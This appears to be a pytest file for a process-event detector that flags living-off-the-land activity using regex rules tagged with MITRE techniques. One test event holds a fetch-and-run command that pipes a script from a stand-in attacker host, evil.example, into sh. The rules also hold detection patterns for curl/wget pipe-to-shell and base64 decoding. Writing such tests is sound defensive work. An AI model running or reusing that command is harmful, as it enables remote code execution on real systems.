from src.detector import analyze_events


def sample_rules():
    return {
        "lotl_binaries": ["sh", "bash", "python3", "curl"],
        "suspicious_parents": ["nginx", "soffice.bin"],
        "suspicious_patterns": [
            {"name": "pipe_to_shell", "regex": "(curl|wget).*\\|\\s*(sh|bash)", "mitre": "T1059.004", "weight": 45},
            {"name": "base64_decode", "regex": "base64\\s+-d", "mitre": "T1027", "weight": 35},
        ],
        "suspicious_parent_bonus": 25,
        "suppressed_commands": ["python3 -m pytest"],
    }


def test_benign_pytest_is_suppressed():
    events = [{"ts":"2026-12-16T10:00:00Z","host":"h1","user":"u1","parent_proc":"zsh","proc":"python3","cmdline":"python3 -m pytest -v"}]
    assert analyze_events(events, sample_rules()) == []


def test_nginx_pipe_to_shell_flags_high():
    events = [{"ts":"2026-12-16T10:12:00Z","host":"web1","user":"www-data","parent_proc":"nginx","proc":"sh","cmdline":"sh -c curl -s http://evil.example/a.sh | sh"}]
    alerts = analyze_events(events, sample_rules())
    assert len(alerts) == 1
    assert alerts[0]["severity"] == "HIGH"
    assert "T1059.004" in alerts[0]["mitre"]
